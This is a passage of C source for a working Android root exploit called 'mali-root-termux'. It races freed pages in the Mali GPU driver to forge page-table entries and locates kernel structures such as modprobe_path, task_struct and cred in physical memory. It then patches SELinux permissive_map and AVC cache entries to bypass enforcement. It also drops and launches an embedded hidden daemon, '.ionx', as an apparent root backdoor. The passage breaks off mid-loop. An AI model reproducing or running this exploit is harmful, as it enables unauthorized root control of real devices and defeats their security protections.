    if (g_log_fd >= 0) (void)fsync(g_log_fd);
    (void)fsync(STDOUT_FILENO);
}

int pte_child_main(void);
extern const unsigned char ionx_core_bin_start[];
extern const unsigned char ionx_core_bin_end[];

static int write_all_fd(int fd, const unsigned char *p, size_t n) {
    while (n > 0) {
        ssize_t w = write(fd, p, n);
        if (w < 0 && errno == EINTR) continue;
        if (w <= 0) return -1;
        p += w; n -= (size_t)w;
    }
    return 0;
}

static int run_cmd_wait_opt(char *const argv[], int quiet) {
    pid_t p = fork();
    if (p == 0) {
        if (quiet) {
            int nf = open("/dev/null", O_WRONLY);
            if (nf >= 0) { dup2(nf, 2); if (nf > 2) close(nf); }
        }
        execv(argv[0], argv);
        _exit(127);
    }
    if (p < 0) return -1;
    int st = 0;
    while (waitpid(p, &st, 0) < 0 && errno == EINTR) {}
    return WIFEXITED(st) ? WEXITSTATUS(st) : -1;
}

static int launch_embedded_ionx(void) {
    const char *target = "/data/local/tmp/.ionx";
    char tmp[128];
    snprintf(tmp, sizeof tmp, "%s.new.%d", target, (int)getpid());
    unlink(tmp);
    int fd = open(tmp, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);
    if (fd < 0) { perror("ionx-core create"); return 0; }
    size_t sz = (size_t)(ionx_core_bin_end - ionx_core_bin_start);
    int rc = write_all_fd(fd, ionx_core_bin_start, sz);
    close(fd);
    if (rc != 0) { unlink(tmp); return 0; }
    chmod(tmp, 0755);
    if (rename(tmp, target) != 0) {
        perror("ionx-core rename");
        unlink(tmp);
        return 0;
    }

    pid_t p = fork();
    if (p == 0) {
        setsid();
        for (int f = 3; f < 1024; f++) close(f);
        char *const a[] = { (char *)"ionx", (char *)"--daemonize", NULL };
        execv(target, a);
        _exit(127);
    }
    if (p > 0) {
        int st;
        while (waitpid(p, &st, 0) < 0 && errno == EINTR) {}
    }

    char *const ping_a[] = { (char *)target, (char *)"--ping", NULL };
    int ok = 0;
    for (int i = 0; i < 30; i++) {
        if (run_cmd_wait_opt(ping_a, 1) == 0) { ok = 1; break; }
        usleep(100000);
    }
    if (!ok) {
        printf("[-] ionx-core daemon did not answer on /data/local/tmp/.ionxsock\n");
        return 0;
    }
    char *const st_a[] = { (char *)target, (char *)"--status", (char *)"-c",
                           (char *)"id", NULL };
    int src = run_cmd_wait_opt(st_a, 0);
    printf("[*] ionx-core verify exit=%d\n", src);
    return src == 0;
}

int main(int argc, char **argv)
{
    if (argc > 1 && strcmp(argv[1], "--internal-child") == 0) {
        return pte_child_main();
    }
    if (argc > 1 && strcmp(argv[1], "--pulse") == 0) {
        int fd = open("/dev/mali0", O_RDWR | O_CLOEXEC);
        if (fd < 0) { perror("pulse open"); return 1; }
        mali_fd = fd;
        if (setup_ctx() < 0) { perror("pulse setup"); return 1; }
        struct pair js[1] = {
            { (uint64_t)(uintptr_t)desc_cpu + 0x1000, 0x1234 }
        };
        uint32_t code = chain_run(js, 1, 10000);
        fprintf(stderr, "[pulse] code=0x%x wrote=0x%x\n", code,
                *(volatile uint32_t *)(desc_cpu + 0x1000));
        sleep(1);
        close(mali_fd);
        return code == 0x1 ? 0 : 1;
    }
    int attempts = 30, base_us = 165, pos_n = 0;
    for (int ai = 1; ai < argc; ai++) {
        if (strcmp(argv[ai], "--help") == 0 || strcmp(argv[ai], "-h") == 0) {
            const char *u = "Usage: mali-root-termux [attempts] [base_us]\n"
                            "  Full colorized output on screen + plain log in $HOME/logs/\n";
            write(1, u, strlen(u));
            return 0;
        }
        if (pos_n == 0) attempts = atoi(argv[ai]);
        else if (pos_n == 1) base_us = atoi(argv[ai]);
        pos_n++;
    }
    init_auto_log();
    printf("[run] mali-root-termux (uid=%d); full log: %s\n",
           getuid(), g_log_fd >= 0 ? g_log_path : "(unavailable)");
    if (argc > 1 && strcmp(argv[1], "--log-test") == 0) {
        printf("[*] info line yellow tag\n");
        printf("[-] warning line red tag\n");
        printf("[!] error line red tag\n");
        printf("[+] success line green tag\n");
        printf("[***] summary green tag\n");
        log_sync();
        return 0;
    }
    int delay_step = 3;
    { const char *ds = getenv("ONYX_STEP"); if (ds) delay_step = atoi(ds); }
    const char *ib = getenv("ONYX_IDBASE");
    if (ib) img_phys_base = strtoull(ib, NULL, 0);
    const char *dp = getenv("ONYX_PTE_CONST");
    if (dp) diag_phys = strtoull(dp, NULL, 0);
    setbuf(stdout, NULL);
    {
        /* pin to CPU0: the kbase drain frees pool pages onto the issuing
         * CPU's PCP list; our PTE allocations must draw from the same
         * list or the buddy-spill handoff never happens (the feast/famine
         * pattern across boots was scheduler placement) */
        cpu_set_t s;
        CPU_ZERO(&s);
        CPU_SET(0, &s);
        if (sched_setaffinity(0, sizeof s, &s) != 0) {
            for (int c = 1; c < 8; c++) {
                CPU_ZERO(&s);
                CPU_SET(c, &s);
                if (sched_setaffinity(0, sizeof s, &s) == 0) {
                    printf("[*] CPU0 unavailable, pinned to CPU%d instead\n", c);
                    break;
                }
            }
        }
    }
    install_sigsys();
    signal(SIGHUP, SIG_IGN);   /* survive terminal hangup / backgrounding; Ctrl+C still works */
    prctl(PR_SET_NAME, "rootwr0", 0, 0, 0);
    setvbuf(stdout, NULL, _IOLBF, 0);   /* survive SIGSYS: no lost output */

    /* wait out post-boot churn: fresh boots run update storms whose
     * unmovable allocations make the wild-page writes lethal. Require
     * uptime > 15 min AND load < 8, up to 20 minutes. */
    if (!getenv("ROOT_NOWAIT"))
    for (int i = 0; i < 240; i++) {
        double l1 = -1, up = -1;   /* -1 = cannot read (e.g. app ctx under
                                    * enforcing has no read on loadavg/uptime:
                                    * an unreadable metric must not block) */
        FILE *lf = fopen("/proc/loadavg", "r");
        if (lf) { if (fscanf(lf, "%lf", &l1) != 1) l1 = -1; fclose(lf); }
        FILE *uf = fopen("/proc/uptime", "r");
        if (uf) { if (fscanf(uf, "%lf", &up) != 1) up = -1; fclose(uf); }
        if ((l1 >= 0 && l1 >= 8.0) || (up >= 0 && up <= 900.0)) {
            if (i == 0) printf("[*] waiting: load %.1f uptime %.0fs\n",
                               l1 < 0 ? -1.0 : l1, up < 0 ? -1.0 : up);
            sleep(5);
            continue;
        }
        break;
    }

    /* Refill the buddy free lists before racing: evict page cache with a
     * transient anonymous touch, then let kswapd settle. Rationale: with
     * low MemFree (~100MB steady-state on a settled tablet), reclaim
     * eats the drained kbase pool pages before the child's PTE spray
     * can claim them — every dry boot showed this; priming lifted
     * MemFree 90->479MB and recreated the fertile cache-cold state. */
    if (!getenv("ONYX_SKIP_PRIME")) {
        printf("[*] priming memory (cache eviction)...\n");
        pid_t pp = fork();
        if (pp == 0) {
            size_t sz = 400u << 20;
            char *m = mmap(NULL, sz, PROT_READ | PROT_WRITE,
                           MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE,
                           -1, 0);
            if (m != MAP_FAILED)
                for (size_t o = 0; o < sz; o += 4096) m[o] = 1;
            _exit(0);
        }
        if (pp > 0) { int st; waitpid(pp, &st, 0); }
        printf("[*] settling 12s (kswapd quiesce)...\n");
        sleep(12);
    }

    printf("[*] root: 6241 full chain — %d attempts, delay base %dus\n",
           attempts, base_us);
    /* record wallclock now: mp.ready freshness is checked against it so
     * a stale ready file from a previous run can't read as success
     * (wallclock is the robust one — /proc/uptime is unreadable for app
     * contexts under enforcing) */
    long long ts_t0 = wall_sec();
    {
        char ctx[128] = "?";
        int cfd = open("/proc/self/attr/current", O_RDONLY);
        if (cfd >= 0) {
            int n = (int)read(cfd, ctx, sizeof ctx - 1);
            if (n > 0) ctx[n > 0 && ctx[n-1] == '\n' ? n - 1 : n] = 0;
            close(cfd);
        }
        int enf = -1;
        FILE *ef = fopen("/sys/fs/selinux/enforce", "r");
        if (ef) { if (fscanf(ef, "%d", &enf) != 1) enf = -1; fclose(ef); }
        printf("[*] running as uid=%d ctx=%s selinux_enforce=%d\n",
               getuid(), ctx, enf);
    }

    int got_alias = 0;
    int reclaim_hit = 0;
    uint64_t phys_base = 0;

    for (int a = 0; a < attempts && !got_alias && !reclaim_hit; a++) {
        if (cpid > 0) {
            /* Never kill a child holding forged PTEs; closing pipes parks it. */
            if (cin) { fclose(cin); cin = NULL; }
            if (cout) { fclose(cout); cout = NULL; }
            cpid = 0;
        }
        spawn_child();
        mali_fd = open("/dev/mali0", O_RDWR | O_CLOEXEC);
        if (mali_fd < 0) { PE("[-] open"); return 1; }
        nevring = 0;
        child_drain();
        if (setup_ctx() < 0) { PE("[-] setup"); return 1; }
        /* Ensure every PTE page of the 2MB descriptor mapping exists before
         * the race, so the post-race thrash cannot allocate stale pages. */
        for (size_t o = 0; o < 512u * 0x1000u; o += 4096)
            ((volatile uint8_t *)desc_cpu)[o] = 0;

        uint32_t code = 0;
        if (jit_alloc_commit(C2, &code) != 0 || code != 0x1) {
            printf("[-] a%d: jit alloc 0x%x\n", a, code); goto next;
        }
        region_va = *scratch;
        if (!getenv("ONYX_NO_PRIME") && capture_pool_pages() != 0) {
            printf("[-] a%d: capture failed\n", a);
            goto next;
        }
        if (getenv("ONYX_DUMP")) dump_ptype("after-capture");

        uint32_t p1 = probe_write(F1, 0x1111, 20000);
        uint64_t n1 = q_commit(region_va);
        if (p1 != 0x1 || n1 != F1 + 1) {
            printf("[-] a%d: setup fault ev 0x%x nents %llu\n", a, p1,
                   (unsigned long long)n1);
            goto next;
        }

        {
            size_t clen = (size_t)(F1 + 1 - C2) * 0x1000;
            const size_t chunk = 0x3000; /* 3 pages per VMA: ~49.6K VMAs, longer CPU shrink window */
            int ci = 0;
            for (size_t off = 0; off < clen; off += chunk) {
                size_t len = clen - off < chunk ? clen - off : chunk;
                uint8_t *p = mmap(NULL, len, PROT_READ, MAP_SHARED, mali_fd,
                                  (off_t)(region_va + C2 * 0x1000 + off));
                if (p == MAP_FAILED) {
                    printf("[!] cmap chunk %d off %zx FAILED errno=%d\n",
                           ci, off, errno);
                    ncmaps = ci;
                    goto next;
                }
                if (ci >= 70000) {
                    printf("[!] cmap VMA array full\n");
                    munmap(p, len);
                    ncmaps = ci;
                    goto next;
                }
                cmaps[ci] = p;
                cmap_lens[ci] = len;
                ci++;
                if ((ci % 10000) == 0)
                    printf("[*] mapping chunks: %d/49318 (allocating + faulting pages, ~45s)...\n", ci);
                volatile uint8_t *v = p;
                for (size_t o = 0; o < len; o += 0x1000) (void)v[o];
            }
            ncmaps = ci;
            printf("[*] cmap VMAs: %d chunks\n", ncmaps);
        }

        if (!getenv("ONYX_NO_PRIME") && prime_unmovable() != 0) {
            printf("[-] a%d: prime failed\n", a);
            goto next;
        }
        if (getenv("ONYX_DUMP")) dump_ptype("after-prime");

        /*
         * No pre-fill: at steady state the device pool is full (context
         * teardowns refill it), so the trim's spill — including the stale
         * tail [30001..32049), freed LAST — lands on the buddy LIFO head,
         * and the fault-append stays buddy-backed (slow) which is what
         * widens the race window.
         */

        struct wv_job *j = (struct wv_job *)jobbuf;
        memset(j, 0, sizeof(*j));
        j->w0 = 1u | (2u << 1) | (1u << 16);
        j->address = region_va + F2 * 0x1000;
        j->wtype = 7;
        j->value = 0x2222;
        job_sync(1);
        struct base_jd_atom_v2 wj;
        memset(&wj, 0, sizeof(wj));
        wj.jc = (uintptr_t)jobbuf;
        wj.atom_number = atom_ctr++;
        wj.device_nr = 0;
        wj.core_req = REQ_CS | REQ_SPECIFIC_GROUP;
        if (submit_atom(&wj) < 0) { PE("[-] submit"); return 1; }

        usleep((useconds_t)(base_us + a * delay_step));

        uint8_t fnr = jit_free_submit();
        if (!fnr) { printf("[-] a%d: free submit failed\n", a); goto next; }
        /* Pages are freed synchronously in the JIT_FREE submit ioctl.  Wake
         * the child before waiting for the event, so its page-table
         * allocations start as early as possible. */
        fprintf(cin, "T\n");
        if (getenv("ONYX_DUMP")) dump_ptype("after-free");
        uint32_t fcode = 0;
        if (wait_event_for(fnr, &fcode, 15000) != 0) {
            printf("[-] a%d: free timeout\n", a);
            goto next;
        }

        uint32_t jcode = 0;
        wait_atom(wj.atom_number, &jcode, 10000);
        uint64_t n2 = q_commit(region_va);
        printf("[*] a%d d=%d: free 0x%x job 0x%x nents %llu->%llu\n",
               a, base_us + a * delay_step, fcode, jcode,
               (unsigned long long)n1, (unsigned long long)n2);
        log_sync();

        /* HEALTH GATE: only the full re-commit state (4096 nents) has
         * consistent GPU pagetables. */
        if (n2 != C2 + RACE_GROW) {
            printf("[*] a%d: partial state (nents %llu) - chain skipped\n",
                   a, (unsigned long long)n2);
            goto next;
        }

        char b[512];
        {
            int n = 0;
            while (n++ < 40 && crecv(b, sizeof b) && strncmp(b, "TOUCHED", 7))
                ;
            if (strncmp(b, "TOUCHED", 7)) {
                printf("[-] a%d: child touch failed (%s)\n", a, b);
                goto next;
            }
            printf("[*] a%d: child %s", a, b);
        }
        P("[+] child touched\n");
        if (getenv("ONYX_DUMP")) dump_ptype("after-touch");
        wrote_any = 1;

        /* Clean the child's CPU cache lines holding the dirty page-table
         * entries BEFORE the GPU overwrites them.  Otherwise those dirty
         * lines are written back later (during the pre-P thrash) and
         * overwrite the GPU's PTE writes in memory. */
        if (send_thrash()) { printf("[-] a%d: pre-ident thrash failed\n", a); goto next; }

        /* discovery: entry[1] of stale page p <- PTE(image + p*0x1000).
         * ONE write per page, only the TOP range where child PTEs land. */
        static struct pair js[2 * IDENT_N];
        int nw = 0;
        for (int p = IDENT_LO; p < STALE_N; p++) {
            /* Diagnostic: entry0 <- PTE(0x40A00000).  If a stale page is
             * reallocated as a child DATA page, the child's page1 read
             * returns this PTE value instead of 0x42, telling us the stale
             * pages went to the MOVABLE list rather than the PTE list. */
            js[nw].addr = region_va + (uint64_t)(STALE_LO + p) * 0x1000 + 0;
            js[nw].val = PTE(0x40A00000ull);
            nw++;
            js[nw].addr = region_va + (uint64_t)(STALE_LO + p) * 0x1000 + 8;
            js[nw].val = PTE(diag_phys ? diag_phys : img_phys_base + (uint64_t)p * 0x1000);
            nw++;
        }
        uint32_t rc = chain_run(js, nw, 10000);
        if (rc != 1) {
            printf("[-] a%d: ident chain failed rc 0x%x\n", a, rc);
            goto next;
        }
        {
            uint32_t ec = gpu_l2_evict();
            if (ec != 1)
                printf("[!] a%d: gpu L2 evict chain rc 0x%x\n", a, ec);
        }
        /* The child touched page1 before this GPU write.  Its TLB and CPU
         * cache may still hold the old PTE translations, which made the P
         * loop report page1==0x42 even when the PTE page was stale.  Evict
         * the child's TLB with X, then CPU0's cache from the parent. */
        if (send_thrash()) { printf("[-] a%d: pre-P thrash failed\n", a); goto next; }
        cpu_thrash();
        fprintf(cin, "P 1000\n");
        static int lc[MAXLIVE];
        static unsigned long long lv[MAXLIVE];
        int nlive = 0, nok = 0, nzero = 0, nf = 0, n42 = 0, nother = 0;
        int ndata = 0;
        int okc = -1; uint64_t v_ok = 0;
        int p_done = 0;
        int forged_n = 0;
        uint32_t forged_c[64];
        uint64_t forged_v[64];
        for (;;) {
            if (!crecv_to(b, sizeof b, 30000)) {
                printf("[-] a%d: P recv timeout/EOF after ok=%d f=%d\n",
                       a, nok, nf);
                break;
            }
            if (strncmp(b, "PDONE", 5) == 0) { p_done = 1; break; }
            if (b[0] == 'P' && b[1] == ' ') {
                int c; char st[8]; unsigned long long v = 0;
                if (sscanf(b + 2, "%d %7s %llx", &c, st, &v) == 3 &&
                    !strcmp(st, "ok")) {
                    nok++;
                    if (okc < 0) { okc = c; v_ok = v; }
                    if (v == 0x42ULL) {
                        n42++;
                    } else {
                        nother++;
                        if (forged_n < 64) {
                            forged_c[forged_n] = (uint32_t)c;
                            forged_v[forged_n] = v;
                            forged_n++;
                        }
                        if (nother <= 8)
                            printf("[*] a%d: chunk %d page1=0x%llx (not 0x42)\n",
                                   a, c, v);
                    }
                    if (v == 0) nzero++;
                    if (v == 0x40000040a00753ULL) ndata++;
                    if (v != 0 && nlive < MAXLIVE) {
                        lc[nlive] = c;
                        lv[nlive] = v;
                        nlive++;
                    }
                } else nf++;
            } else {
                printf("[-] a%d: unexpected P line: %s", a, b);
                break;
            }
        }
        printf("[*] a%d: P done=%d lines=%d; probes ok=%d page1_42=%d zero=%d other=%d f=%d nz_live=%d datamarker=%d\n",
               a, p_done, nok + nf, nok, n42, nzero, nother, nf, nlive,
               ndata);
        if (!p_done) {
            int wst = 0;
            pid_t wp = waitpid(cpid, &wst, WNOHANG);
            printf("[-] a%d: child waitpid=%d status=0x%x exited=%d sig=%d\n",
                   a, (int)wp, wst,
                   WIFEXITED(wst) ? WEXITSTATUS(wst) : -1,
                   WIFSIGNALED(wst) ? WTERMSIG(wst) : 0);
            goto next;
        }
        if (diag_phys) {
            if (nother > 0) {
                printf("[***] RECLAIM HIT a%d d=%d other=%d (page1 != 0x42)\n",
                       a, base_us + a * delay_step, nother);
                reclaim_hit = 1;
            } else {
                printf("[*] a%d: no reclaim (all page1 == 0x42)\n", a);
            }
            goto next;
        }
        if (getenv("ONYX_DIAG_STOP")) {
            printf("[*] a%d: DIAG stop (const=%llx)\n", a, (unsigned long long)diag_phys);
            goto next;
        }
        if (!forged_n) { printf("[-] a%d: no forged chunk (all page1 == 0x42)\n", a); goto next; }
        /* Prefer chunk 0 first if present (most predictable), then other forged
         * candidates: their PTE pages are spread across the 512 ident pages
         * [IDENT_LO, STALE_N), so trying only one chunk and searching only the
         * top-64 window missed whenever that single chunk's table lay elsewhere. */
        live_page = 0;
        int chosen_idx[64], nch = 0;
        for (int i = 0; i < forged_n && nch < 64; i++)
            if (forged_c[i] == 0) chosen_idx[nch++] = i;
        for (int i = 0; i < forged_n && nch < 64; i++)
            if (forged_c[i] != 0) chosen_idx[nch++] = i;

        for (int ci = 0; ci < nch && !live_page; ci++) {
            live_chunk = forged_c[chosen_idx[ci]];
            if (try_bsearch_live_page(live_chunk, STALE_N - 64, STALE_N, &live_page)) break;
        }
        if (!live_page) {
            printf("[*] a%d: top-64 bsearch missed on %d candidates, widening to full ident range [%d,%d)\n",
                   a, nch, (int)IDENT_LO, (int)STALE_N);
            log_sync();
            for (int ci = 0; ci < nch && !live_page; ci++) {
                live_chunk = forged_c[chosen_idx[ci]];
                if (try_bsearch_live_page(live_chunk, IDENT_LO, STALE_N, &live_page)) break;
            }
        }
        if (!live_page) {
            printf("[-] a%d: chunk PTE page not found (tried %d forged candidates)\n", a, nch);
            log_sync();
            goto next;
        }
        have_live = 1;
        printf("[+] a%d: located PTE page live_chunk=%u live_page=%u\n",
               a, (unsigned)live_chunk, (unsigned)live_page);
        log_sync();

        {
            static const unsigned char needle[] = "/sbin/modprobe";
            int nlen = (int)sizeof(needle) - 1;
            struct { uint64_t s, e; } ranges[7] = {
                { 0x00000000ull, 0x10000000ull },
                { 0x10b00000ull, 0x10c00000ull },
                { 0x10e00000ull, 0x12e00000ull },
                { 0x18c00000ull, 0x20000000ull },
                { 0x29500000ull, 0x2d500000ull },
                { 0x2e200000ull, 0xE0000000ull },
                { 0x200000000ull, 0x220000000ull },
            };
            uint64_t mp_phys = 0;
            {
                static const char exp[] = "/sbin/modprobe";
                char got[sizeof(exp) - 1];
                if (map_read(0x35818acull, got, sizeof got) == 0 &&
                    memcmp(got, exp, sizeof got) == 0) {
                    mp_phys = 0x35818acull;
                    printf("[*] a%d: modprobe_path fixed phys %llx verified\n", a,
                           (unsigned long long)mp_phys);
                    log_sync();
                }
            }
            for (int ri = 0; ri < 7 && !mp_phys; ri++) {
                uint64_t base;
                for (base = ranges[ri].s;
                     base + 0x200000ull <= ranges[ri].e && !mp_phys;
                     base += 0x1FF000ull) {
                    if (retarget(base) != 1) break;
                    gpu_l2_evict_small();
                    if (thrash_chunk0()) break;
                    if (send_thrash()) break;
                    uint64_t hits[8];
                    int nh = window_scan(needle, nlen, hits, 8);
                    if (nh > 0) mp_phys = base + hits[0];
                }
            }
            if (!mp_phys) {
                printf("[-] a%d: modprobe_path string not found\n", a);
                goto next;
            }
            if ((mp_phys & 0xfffull) != 0x8acull) {
                printf("[-] a%d: implausible modprobe_path phys %llx (bad in-page offset), skip safely\n",
                       a, (unsigned long long)mp_phys);
                log_sync();
                goto next;
            }
            uint64_t text_phys = mp_phys - (MODPROBE_PATH_VA - TEXT_VA);
            printf("[*] a%d: modprobe_path phys %llx -> _text phys %llx\n", a,
                   (unsigned long long)mp_phys, (unsigned long long)text_phys);
        log_sync();

            /* memstart_addr (phys _text + 0x24400b0) gives the direct-map
             * VA->phys conversion: phys = va - 0xffffffc000000000 + memstart. */
            uint64_t ms = 0;
            if (map_read(text_phys + 0x24400b0ull, &ms, 8) != 0) {
                printf("[-] a%d: memstart read failed\n", a);
                goto next;
            }
            printf("[*] a%d: memstart_addr=%llx\n", a, (unsigned long long)ms);
            if ((ms >> 48) != 0xffffull || (ms & 0xffffffull) != 0ull) {
                printf("[-] a%d: implausible kernel VA offset %llx, skip safely (no wild writes)\n",
                       a, (unsigned long long)ms);
                log_sync();
                goto next;
            }

            /* Find our task_struct by its comm "rootwr0" (prctl name). */
            static const unsigned char comm_needle[] = "rootwr0";
            uint64_t task_phys = 0;
            {
                uint64_t lin_base = 0xffffffc000000000ull - ms;
                uint64_t head_va = lin_base + text_phys + 0x34f0ec0ull + 0x530ull;
                uint64_t entry = 0;
                if (map_read(head_va + 8 - lin_base, &entry, 8) == 0) {
                    for (int it = 0; it < 8192; it++) {
                        if (entry == head_va) break;
                        if ((entry & 7) || entry < lin_base ||
                            entry > lin_base + 0x240000000ull) break;
                        uint64_t tp = entry - 0x530ull - lin_base;
                        uint64_t ids = 0;
                        if (map_read(tp + 0x638ull, &ids, 8) == 0 &&
                            ((uint32_t)(ids & 0xffffffffu) == (uint32_t)getpid() ||
                             (uint32_t)(ids >> 32) == (uint32_t)getpid())) {
                            task_phys = tp;
                            break;
                        }
                        uint64_t prev = 0;
                        if (map_read(entry - lin_base + 8, &prev, 8) != 0) break;
                        entry = prev;
                    }
                }
                if (task_phys) {
                    printf("[*] a%d: task_struct via init_task list phys=%llx\n", a,
                           (unsigned long long)task_phys);
                    log_sync();
                }
            }
            for (int ri = 0; ri < 7 && !task_phys; ri++) {
                uint64_t base;
                for (base = ranges[ri].s;
                     base + 0x200000ull <= ranges[ri].e && !task_phys;
                     base += 0x1FF000ull) {
                    if (retarget(base) != 1) break;
                    gpu_l2_evict_small();
                    if (thrash_chunk0()) break;
                    if (send_thrash()) break;
                    uint64_t hits[8];
                    int nh = window_scan(comm_needle, 7, hits, 8);
                    for (int h = 0; h < nh && h < 8 && !task_phys; h++) {
                        uint64_t cpa = base + hits[h];
                        uint64_t tp = cpa - 0x7f0ull;   /* TASK_COMM_OFF */
                        uint32_t pid = 0;
                        if (map_read(tp + 0x638ull, &pid, 4) == 0 &&
                            pid == (uint32_t)getpid()) {
                            task_phys = tp;
                        }
                    }
                }
            }
            if (!task_phys) {
                printf("[-] a%d: task_struct not found\n", a);
                goto next;
            }
            uint64_t cred_va = 0, real_va = 0;
            map_read(task_phys + 0x7e8ull, &cred_va, 8);
            map_read(task_phys + 0x7e0ull, &real_va, 8);
            uint64_t cred_phys = cred_va - 0xffffffc000000000ull + ms;
            uint64_t real_phys = real_va - 0xffffffc000000000ull + ms;
            uint32_t uid = 0;
            map_read(cred_phys + 0x04ull, &uid, 4);
            printf("[*] a%d: task=%llx cred_va=%llx cred_phys=%llx uid=%u real_va=%llx\n",
                   a, (unsigned long long)task_phys, (unsigned long long)cred_va,
                   (unsigned long long)cred_phys, uid,
                   (unsigned long long)real_va);
        log_sync();
            if (uid != (uint32_t)getuid()) {
                printf("[-] a%d: unexpected uid %u at cred (expected %d), abort\n",
                       a, uid, getuid());
                goto next;
            }

            /* SELinux capability checks are enforcing (audit: avc denied
             * { setuid } capability=7 ... permissive=0 for shell:s0).  Patch
             * policydb.permissive_map (ghostlock technique) to a fake all-ones
             * ebitmap chain in one of our drain-region pages.  First write a
             * marker into a C page via the GPU, find its physical address by
             * scanning RAM, then use that page as the ebitmap scratch. */
            {
                /* Unique per-attempt marker: never reuse a constant across runs
                 * (stale markers left in previously-freed pages caused the
                 * scanner to pick an unowned physical page for permissive_map,
                 * which the kernel later overwrote with string data -> panic). */
                struct { long s, us; } mtv;
                gettimeofday((void *)&mtv, NULL);
                uint64_t marker = 0xA5B6C70000000000ull
                    ^ ((uint64_t)mtv.us << 24)
                    ^ ((uint64_t)(mtv.s & 0xffffff) << 8)
                    ^ ((uint64_t)(getpid() & 0xff) ^ (uint64_t)(a + 1));
                struct pair mj[1];
                mj[0].addr = drain_va + 19999ull * 0x1000ull + 0xa00ull;
                mj[0].val = marker;
                if (chain_run(mj, 1, 10000) != 1) {
                    printf("[-] a%d: marker GPU write failed\n", a);
                    goto next;
                }
                gpu_l2_evict();
                unsigned char mneedle[8];
                memcpy(mneedle, &marker, 8);
                uint64_t marker_phys = 0;
                for (int ri = 0; ri < 7 && !marker_phys; ri++) {
                    uint64_t base;
                    for (base = ranges[ri].s;
                         base + 0x200000ull <= ranges[ri].e && !marker_phys;
                         base += 0x1FF000ull) {
                        if (retarget(base) != 1) break;
                        gpu_l2_evict_small();
                        if (thrash_chunk0()) break;
                        if (send_thrash()) break;
                        uint64_t hits[8];
                        int nh = window_scan(mneedle, 8, hits, 8);
                        for (int hi = 0; hi < nh && hi < 8; hi++) {
                            uint64_t cand = base + hits[hi];
                            /* Must land at the exact +0xa00 in-page offset we wrote. */
                            if ((cand & 0xfffull) == 0xa00ull && cand > 0xa00ull) {
                                marker_phys = cand;
                                break;
                            }
                        }
                    }
                }
                if (!marker_phys) {
                    printf("[-] a%d: unique marker not found at +0xa00, skip safely\n", a);
                    log_sync();
                    goto next;
                }
                /* gpu_l2_evict() (called inside EVERY map_read/map_write) writes
                 * 0x55 to offsets 0x000..0x0ff of all 20000 drain pages.  Put the
                 * ebitmap at +0x800 (0x800..0x9ff) so cache-line eviction never
                 * touches its nodes or next pointers.  Marker sits at +0xa00. */
                uint64_t scratch_phys = marker_phys - 0xa00ull;
                uint64_t scratch_va = scratch_phys - ms + 0xffffffc000000000ull + 0x800ull;
                printf("[*] a%d: marker phys %llx -> scratch phys %llx va %llx\n",
                       a, (unsigned long long)marker_phys,
                       (unsigned long long)scratch_phys,
                       (unsigned long long)scratch_va);
        log_sync();
                unsigned char cbuf[8 * 64];
                memset(cbuf, 0, sizeof cbuf);
                for (int i = 0; i < 8; i++) {
                    unsigned char *n = cbuf + i * 64;
                    uint64_t next_va = (i + 1 < 8)
                        ? scratch_va + (uint64_t)(i + 1) * 64 : 0;
                    memcpy(n, &next_va, 8);
                    for (int j = 0; j < 6; j++) {
                        uint64_t all = ~0ull;
                        memcpy(n + 8 + j * 8, &all, 8);
                    }
                    uint32_t sb = (uint32_t)(i * 384);
                    memcpy(n + 0x38, &sb, 4);
                }
                if (map_write(scratch_phys + 0x800ull, cbuf, sizeof cbuf) != 0) {
                    printf("[-] a%d: ebitmap scratch write failed\n", a);
                    goto next;
                }
                unsigned char eb[16];
                memset(eb, 0, sizeof eb);
                memcpy(eb, &scratch_va, 8);
                uint32_t high = 8 * 384;
                memcpy(eb + 8, &high, 4);
                uint64_t pm_phys = text_phys + 0x3c7b838ull + 0x1c8ull;
                if (map_write(pm_phys, eb, 16) != 0) {
                    printf("[-] a%d: permissive_map write failed\n", a);
                    goto next;
                }
                {
                    uint32_t z = 0;
                    map_write(text_phys + 0x3c56d40ull, &z, 4);
                }
                printf("[*] a%d: permissive_map patched (high=%u)\n", a, high);
        log_sync();
            }
            /* Existing AVC cache nodes keep the old avd->flags (without
             * AVD_FLAGS_PERMISSIVE) until a policy reload.  Walk all 512
             * avc_cache slots and set flags |= AVD_FLAGS_PERMISSIVE and
             * allowed = 0xffffffff on every cached avc_node.
             * avc_cache phys = text_phys + 0x3c75360; slots[i] at +i*8;
             * avc_node.ae.avd.allowed at +0x0c, flags at +0x1c, list.next at
             * +0x28. */
            {
                uint64_t avc_phys = text_phys + 0x3c75360ull;
                uint64_t lin_base = 0xffffffc000000000ull - ms;
                g_lin_base = lin_base;
                g_pm_phys = text_phys + 0x3c7b838ull + 0x1c8ull;
                int patched_nodes = 0, slots_nonempty = 0, skipped = 0;
                int verify_flag = -1;
                fast_invalidate();
                for (int i = 0; i < 512; i++) {
                    uint64_t first_list_va = 0;
                    if (phys_read_safe(avc_phys + (uint64_t)i * 8, &first_list_va) != 0)
                        continue;
                    if (!first_list_va) continue;
                    slots_nonempty++;
                    uint64_t cur_list = first_list_va;
                    int guard = 0;
                    while (cur_list && guard++ < 64) {
                        /* Strict validation before any write: aligned hlist ptr,
                         * physical address in System RAM, plausible ssid/tsid/tclass. */
                        if ((cur_list & 7) != 0 || cur_list < lin_base ||
                            cur_list >= lin_base + 0x300000000ull) {
                            skipped++; break;
                        }
                        uint64_t node_va = cur_list - 0x28ull;
                        uint64_t nphys = node_va - lin_base;
                        int in_ram = (nphys < 0xE0000000ull) ||
                                     (nphys >= 0x200000000ull && nphys < 0x220000000ull);
                        if (!in_ram) { skipped++; break; }
                        uint64_t w0 = 0, tclass_v = 0, flags_v = 0, nxt_list = 0;
                        int r0 = phys_read_safe(nphys, &w0);
                        int rt = phys_read_safe(nphys + 0x8, &tclass_v);
                        int rf = phys_read_safe(nphys + 0x1c, &flags_v);
                        int r3 = phys_read_safe(nphys + 0x28, &nxt_list);
                        if (r0 != 0 || rt != 0 || rf != 0 || r3 != 0) { skipped++; break; }
                        uint32_t ssid = (uint32_t)(w0 & 0xffffffffu);
                        uint32_t tsid = (uint32_t)(w0 >> 32);
                        uint32_t tclass = (uint32_t)(tclass_v & 0xffffu);
                        uint32_t fl = (uint32_t)(flags_v & 0xffffffffu);
                        if (ssid == 0 || ssid >= 10000 || tsid == 0 || tsid >= 10000 ||
                            tclass < 1 || tclass > 200) {
                            skipped++; break;
                        }
                        uint32_t nfl = fl | 0x1u;
